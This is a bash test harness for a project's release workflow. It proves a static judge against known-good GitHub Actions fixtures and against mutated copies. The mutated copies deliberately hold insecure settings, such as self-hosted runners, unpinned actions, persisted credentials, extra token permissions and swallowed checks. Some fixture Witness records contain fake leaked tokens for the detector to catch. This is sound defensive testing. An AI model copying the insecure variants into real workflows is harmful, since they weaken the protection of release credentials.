#!/usr/bin/env bash
# proves: REQ-CHAIN-007-AC1, REQ-CHAIN-007-AC2, REQ-CHAIN-007-AC3, REQ-CHAIN-007-AC4, REQ-CHAIN-007-AC6, REQ-CHAIN-007-AC7, REQ-CHAIN-007-AC8, REQ-CHAIN-007-AC9, REQ-CHAIN-007-AC10, REQ-CHAIN-007-AC11, REQ-CHAIN-007-AC12, REQ-CHAIN-007-AC13, REQ-CHAIN-007-AC14, REQ-CHAIN-007-AC16, REQ-CHAIN-005-AC4, REQ-REL-017-AC2, REQ-REL-017-AC10, REQ-REL-017-AC11, REQ-REL-017-AC12, REQ-REL-017-AC15, REQ-REL-017-AC17
#
# Release, static half. Runs on ubuntu-24.04 or macOS with: bash, python3 + PyYAML (apt: python3-yaml). No
# network, no secrets, no keys.
# Every judge lives in bin/chain-release-shape.py and is FIRST proven on a known-good fixture and on mutated copies (a judge that cannot fail
# shows nothing), then applied to the real repository, which must pass. Finite grammars and allowlists, no shell analysis. The behaviour of
# the scripts (what they do with stub records, a stub registry and a fake signer) is in bin/chain-release-scripts-test.sh.
set -euo pipefail
root=$(cd "$(dirname "$0")/.." && pwd)
shape="$root/bin/chain-release-shape.py"
work=$(mktemp -d); trap 'rm -rf "$work"' EXIT
pass=0 failn=0
python3 -c 'import yaml' 2> /dev/null || { echo "FAIL PyYAML is required (apt: python3-yaml)"; exit 1; }
ok()  { pass=$((pass + 1)); echo "ok   $1"; }
bad() { failn=$((failn + 1)); echo "FAIL $1"; }
expect() { # expect ok|caught LABEL WORD args...   (WORD: text the fault message must contain, for caught)
  local want=$1 label=$2 word=$3; shift 3; local out rc=0
  out=$(python3 "$shape" "$@" 2>&1) || rc=$?
  if [ "$want" = ok ]; then
    if [ "$rc" = 0 ]; then ok "$label"; else bad "$label -> $out"; fi
  elif [ "$rc" = 1 ] && grep -Fq -- "$word" <<< "$out"; then ok "$label (caught: ${out:0:80})"
  else bad "$label -> rc=$rc, wanted a refusal containing '$word': ${out:0:140}"; fi
}
mutate() { # mutate SRC DST REGEX REPLACEMENT   (a pattern that no longer matches is a FAILURE, never a skipped case)
  python3 - "$1" "$2" "$3" "$4" <<'PY' || { bad "mutation did not apply: $3"; return 1; }
import re, sys
t = open(sys.argv[1]).read()
pat = re.escape(sys.argv[3][1:].replace("\\n", "\n")) if sys.argv[3].startswith("=") else sys.argv[3]
n = re.sub(pat, lambda m: m.expand(sys.argv[4].replace("\\n", "\n")), t, count=1, flags=re.S)
assert n != t, "mutation did not change the fixture"
open(sys.argv[2], "w").write(n)
PY
}
# ---- known-good fixtures ----------------------------------------------------------------------------------------------
python3 - "$work" <<'PY'
import base64, json, os, sys
w = sys.argv[1]
CHK = "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1"
UPL = "actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1"
DWN = "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2"
def dn(name, path=None): return f"      - uses: {DWN}\n        with:\n          name: {name}\n          path: {path or name}\n"
def up(name): return f"      - uses: {UPL}\n        with:\n          name: {name}\n          path: {name}\n"
def inst(t): return f"      - name: install {t}\n        run: bash bin/install-scanner.sh {t}\n"
def wit(step, env, helper="witnessed.sh"):
    e = "".join(f"          {k}: {v}\n" for k, v in env.items())
    return f"      - name: {step}\n" + (f"        env:\n{e}" if env else "") + f"        run: bash bin/{helper} {step} bin/{step}.sh\n"
def renv(step, local=False):
    return f"      - name: {step} record holds no token\n" + f"        run: python3 -I bin/chain-verify.py record-env --record witness-{step}/{step}-collection{'.local' if local else ''}.json\n"
# the federation entries are the release JOB's env, not a step's: the job `release` carries a job-level env of exactly the three non-secret federation entries as literals (the key reference equals RELEASE_KEY_REF in bin/chain-verify.py); no step repeats them: release-verify, release-apks and release-postverify carry no step env, release-publish and release-sign carry exactly the three credentials, release-assets exactly GH_TOKEN
FED = {"AWS_ROLE_ARN": "arn:aws:iam::821302803867:role/fosterstack-cache-release-signing", "AWS_REGION": "us-east-1", "RELEASE_KMS_KEY_REF": "awskms:///alias/fosterstack-release-signing"}
JOBENV = "    env:\n" + "".join(f"      {k}: {v}\n" for k, v in FED.items())
REG = {"DOCKERHUB_USERNAME": "${{ secrets.DOCKERHUB_USERNAME }}", "DOCKERHUB_TOKEN": "${{ secrets.DOCKERHUB_TOKEN }}", "GH_TOKEN": "${{ github.token }}"}
GUARD = "inputs.mode != 'snapshot' && github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v') && startsWith(github.workflow_ref, format('{0}/.github/workflows/release.yml@', github.repository))"
REL_COND = "    if: ${{ " + GUARD + " }}\n"
KMS_REF = "awskms:///alias/fosterstack-release-signing"
def down_list(*pairs): return "".join(dn(n, p) for n, p in pairs)
BUILD_D = (("signed-witness-build", "witness-build"), ("digests", "witness-build"), ("items", "witness-build"))   # no Rebuild record (REQ-REL-017-AC10)
CHECK_D = (("signed-witness-check-ubuntu-24.04", "witness-check/ubuntu-24.04"), ("check-results-ubuntu-24.04", "check-results/ubuntu-24.04"))   # one chip, one record (REQ-REL-017-AC12)
APK_D = (("apk-ubuntu-24.04", "apks/ubuntu-24.04"), ("apk-ubuntu-24.04-arm", "apks/ubuntu-24.04-arm"))
APKREC_D = (("signed-witness-apk-ubuntu-24.04", "witness-apk-ubuntu-24.04"), ("signed-witness-apk-ubuntu-24.04-arm", "witness-apk-ubuntu-24.04-arm"))   # allowed, not required: they fed only the apk comparison
VER_D = BUILD_D + CHECK_D + (("provenance", "provenance"),)      # what release-verify reads: the records of Build and the one Check chip, Check's results and the provenance
REL_D = VER_D + (("dist", "dist"), ("images", "images")) + APK_D + (("release-signed", "release-signed"),)   # the release job: the verified records, what the later steps use (Build's artifacts only, never a rapk), and Sign's release-signed
STEPS6 = ("release-verify", "release-apks", "release-publish", "release-sign", "release-postverify", "release-assets")   # postverify before assets: the GitHub release is created only after postverify passed
def up_paths(name, *paths): return f"      - uses: {UPL}\n        with:\n          name: {name}\n          path: |-\n" + "".join(f"            {p}\n" for p in paths)
def up_checked(name, path=None): return f"      - uses: {UPL}\n        with:\n          name: {name}\n          path: {path or name}\n          if-no-files-found: error\n"
def head(): return f"      - uses: {CHK}\n        with:\n          persist-credentials: false\n"
APPTOK = "actions/create-github-app-token@f418cff399f7aef4c2f0ad47e25ca7a6abbdd6fc # v2.0.6"
MERGE_IF = "    if: ${{ inputs.mode != 'snapshot' && github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v') }}\n"
# REQ-CHAIN-007-AC1 (signer and builder never share a machine) and REQ-REL-017-AC10, AC15, as the jobs of release.yml now are: `compare` holds contents read ONLY (no id-token, no environment, no
# secret): it receives the verify job's candidate and Build's digest list and runs bin/release-candidate-compare.sh as a plain step. `release-verify` needs compare, sign and sign-check and holds contents read only (it runs release-verify under the
# local Witness script with a throwaway key: no identity token), no environment, no secret. `release` needs verify, compare, release-verify and hostile-verdict, holds the environment release, contents write and packages write and NO id-token, no KMS role and no AWS name,
# receives Build's artifacts only (never a rapk) and Sign's release-signed, re-runs release-verify first on its own downloads before any credential step, and runs its six steps under bin/witnessed.sh (a throwaway key).
# `merge` needs release, runs in the environment release-merge with contents read and holds the release-merge App's token as its only credential.
stage = ("name: 'Release'\non:\n  workflow_call:\npermissions: {}\njobs:\n"
         "  compare:\n    needs: [verify, build-assemble]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n    steps:\n" + head()
         + dn("candidate", ".") + dn("digests", "witness-build") + "      - name: the release image must be the candidate, bit for bit\n        run: bash bin/release-candidate-compare.sh candidate.json witness-build/digests.json\n"
         + "  release-verify:\n    needs: [compare, sign, sign-check]\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n    steps:\n" + head()
         + inst("witness") + down_list(*VER_D) + wit("release-verify", {}, "witnessed-local.sh") + renv("release-verify", True) + up_checked("witness-release-verify") + up_checked("release-policy", "policy.json")
         + "  release:\n    needs: [verify, compare, release-verify, hostile-verdict]\n" + REL_COND + "    runs-on: ubuntu-24.04\n    timeout-minutes: 60\n    concurrency:\n      group: release-publish\n      cancel-in-progress: false\n    environment: release\n"
         + "    permissions:\n      contents: write\n      packages: write\n    steps:\n" + head()
         + inst("witness") + inst("cosign") + inst("crane") + down_list(*REL_D)
         + wit("release-verify", {}) + wit("release-apks", {}) + wit("release-publish", REG) + wit("release-sign", REG) + wit("release-postverify", {}) + wit("release-assets", {"GH_TOKEN": "${{ github.token }}"})
         + "".join(renv(x, True) for x in STEPS6) + up("release-evidence") + up_paths("witness-release", *["witness-" + x for x in STEPS6])
         + "  merge:\n    needs: [release, verify]\n" + MERGE_IF + "    runs-on: ubuntu-24.04\n    environment: release-merge\n    permissions:\n      contents: read\n    steps:\n"
         + f"      - uses: {CHK}\n        with:\n          persist-credentials: false\n          fetch-depth: 0\n"
         + f"      - name: mint the auditor App's token\n        id: app-token\n        uses: {APPTOK}\n        with:\n          app-id: ${{{{ secrets.RELEASE_MERGE_APP_ID }}}}\n          private-key: ${{{{ secrets.RELEASE_MERGE_APP_PRIVATE_KEY }}}}\n          repositories: cache\n          permission-contents: write\n"
         + "      - name: merge the tagged commit into main, then main into develop\n        env:\n          GH_TOKEN: ${{ steps.app-token.outputs.token }}\n          TAG: ${{ github.ref_name }}\n          COMMIT: ${{ github.sha }}\n          HOTFIX: ${{ needs.verify.outputs.hotfix }}\n"
         + "        run: |\n          set -euo pipefail\n          bash bin/release-merge.sh main \"$COMMIT\" incoming \"Merge $TAG into main\"\n          bash bin/release-merge.sh develop \"$(git rev-parse origin/main)\" keep \"Merge main into develop\"\n")
open(w + "/stage.yml", "w").write(stage)
def gjob(n, needs=None, cond=None):
    return f"  {n}:\n" + (f"    needs: {needs}\n" if needs else "") + (f"    if: {cond}\n" if cond else "") + "    runs-on: ubuntu-24.04\n    steps:\n      - run: echo hi\n"
NOSNAP = "${{ inputs.mode != 'snapshot' }}"
GATE_S = "${{ " + GUARD + " }}"
# the graph fixture: the jobs of the v0.4 release.yml (REQ-REL-017-AC2) with the needs and the ifs the graph judge reads
BAPKIF = "${{ inputs.mode == 'snapshot' || startsWith(github.ref, 'refs/tags/v') }}"   # build-apk needs nothing: it runs beside verify, in snapshot mode or on a version tag
open(w + "/release.yml", "w").write("name: Release\non:\n  push:\n    tags: [\"v*.*.*\"]\n  workflow_call:\npermissions: {}\njobs:\n" +
    gjob("verify", None, NOSNAP) + gjob("build-apk", None, BAPKIF) + gjob("build-assemble", "build-apk") + gjob("sign", "[build-assemble, compare, scan, verify]", GATE_S)
    + gjob("rebuild-apk", "build-assemble", "${{ inputs.mode == 'snapshot' }}") + gjob("rebuild-assemble", "rebuild-apk", "${{ inputs.mode == 'snapshot' }}")
    + gjob("check-govulncheck", "verify", NOSNAP) + gjob("check", "[check-govulncheck, build-assemble]", NOSNAP) + gjob("sign-check", "[build-assemble, check, sign]", GATE_S)
    + gjob("hostile-verify", "sign") + gjob("hostile-verdict", "hostile-verify")
    + gjob("compare", "[verify, build-assemble]") + gjob("scan", "[build-assemble, compare]", NOSNAP) + gjob("release-verify", "[compare, sign, sign-check]")
    + gjob("release", "[verify, compare, release-verify, hostile-verdict]", GATE_S) + gjob("merge", "[release, verify]", GATE_S) + gjob("live-test-release", "release")
    + gjob("release-failed", "[verify, build-apk, build-assemble, sign, check-govulncheck, check, sign-check, hostile-verify, hostile-verdict, compare, scan, release-verify, release, merge, live-test-release]", NOSNAP))
# the other workflow files: no packages write, no secrets, no release environment; release.yml is the fixture of the stage judge
os.makedirs(w + "/o/.github/workflows", exist_ok=True)
for n in ("main-candidate-rescan", "ci", "persona-uat"):
    open(f"{w}/o/.github/workflows/{n}.yml", "w").write("name: x\non:\n  workflow_call:\njobs:\n  j:\n    runs-on: ubuntu-24.04\n    permissions:\n      contents: read\n      id-token: write\n    steps:\n      - run: bash bin/witnessed.sh j bin/j.sh\n")
open(w + "/o/.github/workflows/release.yml", "w").write(stage)
# bin/release-verify.sh: tag, policy, three stage-starts, check-list, bind-check (no Rebuild record, no apk comparison: REQ-REL-017-AC10)
V = ['for f in release-key-manifest.json release-key-manifest.sig release-key-root.pub; do [ -f ".github/policy/$f" ] && [ ! -L ".github/policy/$f" ] || { echo "release-verify: .github/policy/$f is missing: the release is refused before any credential step" >&2; exit 1; }; done',
     'python3 -I -B bin/chain-verify.py policy make --template .github/policy/release-policy.template.json --tag "$GITHUB_REF_NAME" --out policy.json',
     "python3 -I -B bin/chain-verify.py stage-start --stage release --previous build --record witness-build/build-collection.json --digests witness-build/digests.json --policy policy.json",
     "python3 -I -B bin/chain-verify.py bind-items --policy policy.json --record witness-build/build-collection.json --items witness-build/items.json",
     "python3 -I -B bin/chain-verify.py stage-start --stage release --previous sign --record provenance/provenance.json --digests witness-build/digests.json --policy policy.json --rekor-entries provenance/provenance.rekor.json",
     "python3 -I -B bin/chain-verify.py check-list --policy policy.json --digests witness-build/digests.json --dir witness-check",
     # the govulncheck stream Release hands the evidence step is the ubuntu-24.04 runner's, bound as a product of that runner's scanners record under Check's identity
     "python3 -I -B bin/chain-verify.py bind-check --policy policy.json --record witness-check/ubuntu-24.04/witness-scanners/scanners-collection.json --digests witness-build/digests.json --file check-results/ubuntu-24.04/govulncheck.json --product check-results/govulncheck.json"]
open(w + "/verify.sh", "w").write("#!/usr/bin/env bash\nset -euo pipefail\n" + "\n".join(V) + "\n")
# the five release scripts, plain, using only their tools; and the list that describes them
os.makedirs(w + "/s/bin", exist_ok=True); os.makedirs(w + "/s/.github/policy", exist_ok=True)
BODY = {
 "release-verify": "set -euo pipefail\npython3 bin/chain-verify.py verify --stage build\n",
 "release-compare": "set -euo pipefail\npython3 -I -B bin/release-compare.py\n",
 "release-apks": 'set -euo pipefail\npython3 -I -B bin/apk-tool.py digest apks/a.apk\npython3 -I -B bin/release-postverify.py --before-publish\nbash bin/release-sign-apks.sh --build-dir b --signatures release-signed/apks\n',
 "release-publish": 'set -euo pipefail\nbash bin/release-sign-verify.sh\npython3 bin/release-layout.py images/x "$digest"\ncrane copy "src@$digest" "dst:$tag"\ncrane digest "dst:$tag" | jq -R .\n',
 "release-sign": 'set -euo pipefail\nbash bin/release-sign-verify.sh\npython3 -I -B bin/chain-verify.py bundle-check --bundle b --digest d --public-key build/keys/release.rsa.pub --signing-config c\ncosign login ghcr.io -u x --password-stdin <<< "$GH_TOKEN"\ncosign attach signature --payload p --signature s --rekor-response r "ghcr.io/x@$digest"\ncosign verify --key build/keys/release.rsa.pub "ghcr.io/x@$digest"\ncrane manifest "ghcr.io/x@$digest" > m\ncrane push layout "ghcr.io/x@$digest"\ncosign verify-attestation --key build/keys/release.rsa.pub --type t "ghcr.io/x@$digest"\njq . policy.bundle\n',
 "release-sign-verify": 'set -euo pipefail\npython3 -I -B bin/chain-verify.py bundle-check --bundle b --digest d --public-key build/keys/release.rsa.pub --signing-config c\njq -er .messageSignature.signature b\nsha256sum f\ntrap \'rm -rf "$scratch"\' EXIT\n',
 "release-signatures": 'set -euo pipefail\ndate=$(git log -1 --format=%ct "$GITHUB_SHA")\npython3 -I -B bin/vendor-provenance.py evidence --out evidence\nbash bin/with-aws-token.sh kms-sign --digest d --out s --bundle b\njq . policy.bundle\n',
 "release-stage": 'set -euo pipefail\npython3 -I -B bin/release-gate.py --dir release-upload\n',
 "release-postverify": 'set -euo pipefail\nbash bin/release-stage.sh\npython3 -I bin/release-postverify.py\n',
 "release-assets": 'set -euo pipefail\ngh release create "$GITHUB_REF_NAME" --verify-tag\ngh release upload "$GITHUB_REF_NAME" release-upload/*.json\ngh release download "$GITHUB_REF_NAME" -D release-published\npython3 -I -B bin/release-gate.py --dir release-published --same-as release-upload\n',
}
ROWS = {"release-verify": (["python3"], False, ["bin/chain-verify.py"]), "release-compare": (["python3"], False, ["bin/apk-tool.py", "bin/release-compare.py"]), "release-apks": (["bash", "jq", "python3"], False, ["bin/apk-tool.py", "bin/release-postverify.py", "bin/release-sign-apks.sh"]),
        "release-publish": (["bash", "crane", "jq", "python3", "trap"], False, ["bin/release-layout.py", "bin/release-sign-verify.sh"]), "release-sign": (["bash", "cosign", "crane", "git", "jq", "python3", "sha256sum", "trap"], False, ["bin/chain-verify.py", "bin/release-sign-verify.sh"]),
        "release-sign-verify": (["jq", "python3", "sha256sum", "trap"], False, ["bin/chain-verify.py"]),
        "release-signatures": (["bash", "git", "jq", "python3", "sha256sum", "trap"], "other", ["bin/apk-tool.py", "bin/chain-verify.py", "bin/release-metadata.py", "bin/vendor-provenance.py", "bin/vex-forms.py", "bin/with-aws-token.sh"]),
        "release-assets": (["gh", "jq", "python3"], False, ["bin/release-gate.py"]), "release-stage": (["git", "python3"], False, ["bin/patch-decide.py", "bin/release-gate.py", "bin/release-metadata.py"]),
        "release-postverify": (["bash", "python3"], False, ["bin/release-postverify.py", "bin/release-stage.sh"])}
rows = []
for n, b in BODY.items():
    open(f"{w}/s/bin/{n}.sh", "w").write("#!/usr/bin/env bash\n" + b)
    t, s, r = ROWS[n]
    rows.append({"path": f"bin/{n}.sh", "tools": t, "signs": s, "runs": r, "reason": "fixture"})
open(w + "/s/bin/release-postverify.py", "w").write("import subprocess\n")
rows.append({"path": "bin/release-postverify.py", "tools": ["at", "command", "cosign", "exec", "gh", "jq", "just"], "signs": False, "runs": ["bin/chain-verify.py", "bin/guide_plan_judge.py"], "reason": "fixture"})
open(w + "/s/bin/release-compare.py", "w").write("import sys\n")
rows.append({"path": "bin/release-compare.py", "tools": ["make"], "signs": False, "runs": ["bin/apk-tool.py", "bin/chain-verify.py"], "reason": "fixture"})
open(w + "/s/bin/release-layout.py", "w").write("import sys\n")
rows.append({"path": "bin/release-layout.py", "tools": [], "signs": False, "runs": [], "reason": "fixture"})
open(w + "/s/bin/release-gate.py", "w").write("import sys\n")      # the coverage gate of the release assets: no tag grammar, nothing it starts (REQ-CHAIN-004-AC20)
rows.append({"path": "bin/release-gate.py", "tools": [], "signs": False, "runs": [], "reason": "fixture"})
open(w + "/s/bin/witnessed.sh", "w").write("#!/usr/bin/env bash\nset -euo pipefail\n")
rows.append({"path": "bin/witnessed.sh", "tools": ["timeout", "witness"], "signs": False, "runs": [], "reason": "fixture"})
open(w + "/s/bin/witnessed-local.sh", "w").write("#!/usr/bin/env bash\nset -euo pipefail\n")      # the throwaway-key wrapper the release-verify job runs its step through
rows.append({"path": "bin/witnessed-local.sh", "tools": ["timeout", "witness"], "signs": False, "runs": [], "reason": "fixture"})
json.dump({"scripts": rows}, open(w + "/s/.github/policy/chain-scripts.json", "w"))
# a Witness envelope: payload is base64 of a collection with an environment attestor
col = {"_type": "https://in-toto.io/Statement/v0.1", "predicateType": "https://witness.testifysec.com/attestation-collection/v0.1",
       "predicate": {"name": "release-publish", "attestations": [{"type": "https://witness.dev/attestations/environment/v0.1",
       "attestation": {"os": "linux", "variables": {"HOME": "/home/runner", "CI": "true"}}}]}}
def env(c): return {"payloadType": "application/vnd.in-toto+json", "payload": base64.b64encode(json.dumps(c).encode()).decode(), "signatures": [{"sig": "AAAA"}]}
json.dump(env(col), open(w + "/record.json", "w"))
for name, add in (("r_name", {"GH_TOKEN": "x"}), ("r_dh", {"DOCKERHUB_TOKEN": "x"}),
                  ("r_idt", {"ACTIONS_ID_TOKEN_REQUEST_URL": "u"}), ("r_rt", {"ACTIONS_RUNTIME_TOKEN": "t"}),
                  ("r_val", {"X": "SENTINEL-VALUE-123"}), ("r_jwt", {"X": "eyJhbGciOiJSUzI1NiJ9.eyJzdWIiOiJ4In0.c2ln"})):
    c = json.loads(json.dumps(col)); c["predicate"]["attestations"][0]["attestation"]["variables"].update(add)
    json.dump(env(c), open(f"{w}/{name}.json", "w"))
open(w + "/r_plain.json", "w").write(json.dumps(col))                              # a bare statement, not an envelope
json.dump({"payloadType": "x", "payload": base64.b64encode(b"not json").decode(), "signatures": []}, open(w + "/r_garbage.json", "w"))
PY
expect ok "fixture: the known-good Release jobs of release.yml pass the stage judge" "" stage "$work/stage.yml"
expect ok "fixture: the credentials reach only the steps that need them" "" credentials "$work/stage.yml"
expect ok "fixture: no other chain file holds packages write or a credential" "" others "$work/o"
rm -rf "$work/o_scout"; cp -r "$work/o" "$work/o_scout"; printf '      DOCKERHUB_USERNAME: x\n      DOCKERHUB_SCOUT_TOKEN: y\n' >> "$work/o_scout/.github/workflows/persona-uat.yml"
expect ok "fixture: the rescan's own read-only Scout token and username are a different credential" "" others "$work/o_scout"
expect ok "fixture: the known-good release.yml graph" "" graph "$work/release.yml"
expect ok "fixture: the known-good bin/release-verify.sh" "" verify "$work/verify.sh"
for n in release-verify release-apks release-publish release-sign release-sign-verify release-assets release-postverify; do
  expect ok "fixture: bin/$n.sh is plain (only its tools)" "" scan "$work/s/bin/$n.sh" "$work/s/.github/policy/chain-scripts.json"
done
expect ok "fixture: all release scripts and the helper are listed with tools, signs and runs" "" listed "$work/s/.github/policy/chain-scripts.json" "$work/s"
expect ok "fixture: a Witness record with none of the credentials" "" record "$work/record.json" SENTINEL-VALUE-123
mkdir -p "$work/rm" && expect ok "fixture: none of the old authorization machinery" "" removed "$work/rm"
# ---- the run strings of the real release.yml are EXECUTED: a clean record exits 0, a leaking one exits
# 1, a missing one exits 2
python3 - "$root" "$work" <<'PYX' && ok "AC12 (R4) every record-env run string of the Release jobs of the real release.yml executes: clean 0, leaking 1, missing 2 (seven steps: one in the release-verify job, six in the release job)" || bad "AC12 (R4) the record-env run strings do not execute as the grammar says"
import base64, json, os, re, subprocess, sys, tempfile, yaml
root, work = sys.argv[1], sys.argv[2]
wf = yaml.safe_load(open(root + "/.github/workflows/release.yml"))
runs = [(jn, s["run"]) for jn in ("release-verify", "release") for s in wf["jobs"][jn]["steps"] if "record-env" in (s.get("run") or "")]
assert len(runs) == 7, runs
def env(payload):
    st = {"_type": "https://in-toto.io/Statement/v1", "predicateType": "https://witness.dev/attestations/collection/v0.1", "subject": [], "predicate": {"name": "x", "attestations": [payload]}}
    return json.dumps({"payloadType": "application/vnd.in-toto+json", "payload": base64.b64encode(json.dumps(st).encode()).decode(), "signatures": []})
for jn, run in runs:
    step = re.search(r"witness-(release-[a-z]+)/", run).group(1)
    rec = re.search(r"--record (\S+)", run).group(1)
    for kind, body, want in (("clean", env({"type": "environment", "attestation": {"variables": {"CI": "true"}}}), 0), ("leaking", env({"type": "environment", "attestation": {"variables": {"GH_TOKEN": "x"}}}), 1), ("missing", None, 2)):
        with tempfile.TemporaryDirectory() as d:
            os.symlink(root + "/bin", d + "/bin"); os.symlink(root + "/.github", d + "/.github")     # the verifier reads the helper hashes in .github/policy, as in the checkout
            if body is not None:
                os.makedirs("%s/witness-%s" % (d, step)); open("%s/%s" % (d, rec), "w").write(body)
            r = subprocess.run(["bash", "-c", run], cwd=d, capture_output=True, text=True)
            assert r.returncode == want, (jn, step, kind, r.returncode, want, r.stdout[-200:], r.stderr[-300:])
PYX
# ---- AC1: the stage file, mutated one rule at a time ----------------------------------------------------------------------
m() { # m NAME REGEX REPL WORD LABEL
  if mutate "$work/stage.yml" "$work/$1.yml" "$2" "$3"; then expect caught "$5" "$4" stage "$work/$1.yml"; fi
}
m s_job2    '=jobs:\n  compare:'                    'jobs:\n  extra:\n    runs-on: ubuntu-24.04\n    steps:\n      - run: bash bin/witnessed.sh release-publish bin/release-publish.sh\n  compare:' 'only release-verify'  "AC1 a fifth job that runs a release step"
m s_selfh   'runs-on: ubuntu-24.04'                         'runs-on: self-hosted'                                   'ubuntu-24.04'       "AC1 a self-hosted runner"
m s_envnone '    environment: release\n'                     ''                                                       'environment'        "AC1 no environment (the credentials would not be protected)"
m s_envoth  'environment: release'                          'environment: agent'                                     'environment'        "AC1 another environment"
m s_pkg     '      packages: write\n'                       ''                                                       'permissions'        "AC1 no packages write (cannot publish)"
m s_att     '=      packages: write\n    steps'               '      packages: write\n      attestations: write\n    steps'  'permissions'        "AC1 attestations write"
m s_relid   '=      packages: write\n    steps'               '      packages: write\n      id-token: write\n    steps'     'permissions'        "AC1 (ruling 1 of cache#921) the release job holds an id-token: it holds no KMS role"
m s_relenv  '=    environment: release\n'                    '    environment: release\n    env:\n      AWS_ROLE_ARN: arn:aws:iam::821302803867:role/fosterstack-cache-release-signing\n' 'job keys' "AC1 (ruling 1) the release job carries the KMS role as a job env"
m s_conc    '=      cancel-in-progress: false\n'              '      cancel-in-progress: true\n'                            'concurrency'        "AC1 the release job's publication may be cancelled halfway"
m s_noconc  '=    concurrency:\n      group: release-publish\n      cancel-in-progress: false\n' ''                                       'concurrency'        "AC1 the release job has no concurrency group (two publications could interleave)"
m s_cont    '    environment: release\n'                     '    environment: release\n    container: alpine\n'        'job keys'           "AC1 a job container"
m s_jenv    '    environment: release\n'                     '    environment: release\n    defaults: {run: {shell: bash}}\n' 'job keys'     "AC1 a job key outside the allowed set (defaults on the release job)"
m s_needs   '    environment: release\n'                     '    environment: release\n    needs: x\n'                 'needs'              "AC1 the release job names a second needs (x) besides verify"
m s_unp     'actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1' 'actions/checkout@v4'                          'digest-pinned'      "AC1 an unpinned checkout"
m s_persist 'persist-credentials: false'                    'persist-credentials: true'                              'persist-credentials' "AC1 persisted credentials"
m s_dlname  'name: provenance\n          path: provenance' 'name: not-listed\n          path: provenance'             'download-artifact'  "AC1 a download outside the allowlist"
m s_nocr    '(  release:\n.*?)      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: check-results-ubuntu-24.04\n          path: check-results/ubuntu-24.04\n' '\1' 'release job' "G the ubuntu-24.04 runner's Check results (check-results/ubuntu-24.04/govulncheck.json) are not downloaded: release-sign would have no file to pass"
m s_crpath  '=name: check-results-ubuntu-24.04\n          path: check-results/ubuntu-24.04' 'name: check-results-ubuntu-24.04\n          path: witness-check/ubuntu-24.04' 'check-results-ubuntu-24.04' "G the results land inside witness-check/ (check-list refuses a stray file there)"
m s_dlbin   'name: images\n          path: images'        'name: images\n          path: bin'                           'download-artifact'  "AC1 a download into bin/"
m s_dlgh    'name: dist\n          path: dist'            'name: dist\n          path: .github'                       'download-artifact'  "AC1 a download into .github/"
m s_upname  '=name: witness-release\n          path: |-'    'name: anything\n          path: |-'                  'upload-artifact'  "AC1 an upload outside the allowlist"
m s_uppath  '=            witness-release-publish\n'         '            witness-release-sign\n'                     'upload-artifact'  "AC1 the release job uploads another record directory than its own"
m s_noup    '=      - uses: actions/upload-artifact@043fb46d1a93c77aae656e7c1c64a875d1fc6a0a # v7.0.1\n        with:\n          name: witness-release\n          path: |-\n            witness-release-verify\n            witness-release-apks\n            witness-release-publish\n            witness-release-sign\n            witness-release-postverify\n            witness-release-assets\n' '' 'upload-artifact must upload exactly' "AC1 no upload of the release job's records"
# the Release job checks each of its own six Witness records for a token (REQ-CHAIN-007-AC12) right after the
# witnessed steps and before any upload
m s_re_none '=      - name: release-publish record holds no token\n        run: python3 -I bin/chain-verify.py record-env --record witness-release-publish/release-publish-collection.local.json\n' '' 'Witness records for a token' "AC12 (R4) one of the record checks of the release job is missing"
m s_re_sign '=      - name: release-sign record holds no token\n        run: python3 -I bin/chain-verify.py record-env --record witness-release-sign/release-sign-collection.local.json\n' '' 'Witness records for a token' "AC12 (R4) the record check of release-sign is missing from sign-release"
# S2: the release job runs its six steps under bin/witnessed.sh (a throwaway key, no KMS role) and uploads the six local records; nothing signs them
m s_rel_kms  '=        run: bash bin/witnessed.sh release-publish bin/release-publish.sh\n' '        run: bash bin/witnessed-local.sh release-publish bin/release-publish.sh\n' 'none of checkout' "S2 the release job runs release-publish under another helper than bin/witnessed.sh"
m s_rel_nonloc '=record-env --record witness-release-publish/release-publish-collection.local.json' 'record-env --record witness-release-publish/release-publish-collection.json' 'none of checkout' "Q-e the release job checks the signed form of a record its throwaway-key step never made"
# S2: the release job holds no key: no AWS name, a timeout, Sign's release-signed downloaded, postverify before assets
m s_notmo   '=    timeout-minutes: 60\n' ''                                    'timeout-minutes' "S2 the release job carries no timeout"
m s_longtmo '=    timeout-minutes: 60\n' '    timeout-minutes: 600\n'          'timeout-minutes' "S2 the release job's timeout is above 120 minutes"
m s_awsenv  '=        run: bash bin/witnessed.sh release-sign bin/release-sign.sh\n' '          AWS_REGION: us-east-1\n        run: bash bin/witnessed.sh release-sign bin/release-sign.sh\n' 'AWS name' "S2 an AWS name on a step of the release job"
m s_nosigned '(  release:\n.*?)      - uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          name: release-signed\n          path: release-signed\n' '\1' 'downloads must be exactly' "S2 the release job does not download release-signed (it would push nothing Sign signed)"
m s_assfirst '=      - name: release-postverify\n        run: bash bin/witnessed.sh release-postverify bin/release-postverify.sh\n      - name: release-assets\n        env:\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-assets bin/release-assets.sh\n' '      - name: release-assets\n        env:\n          GH_TOKEN: ${{ github.token }}\n        run: bash bin/witnessed.sh release-assets bin/release-assets.sh\n      - name: release-postverify\n        run: bash bin/witnessed.sh release-postverify bin/release-postverify.sh\n' 'witnessed steps must be exactly' "S2 the release is created before postverify passed (assets before postverify)"

m s_re_path '=record-env --record witness-release-publish/release-publish-collection.local.json' 'record-env --record witness-release-publish/release-verify-collection.local.json' 'none of checkout' "AC12 (R4) a record check that reads another step's record"
m s_re_swallow '=record-env --record witness-release-publish/release-publish-collection.local.json' 'record-env --record witness-release-publish/release-publish-collection.local.json || true' 'none of checkout' "AC12 (R4) a record check whose failure is swallowed"
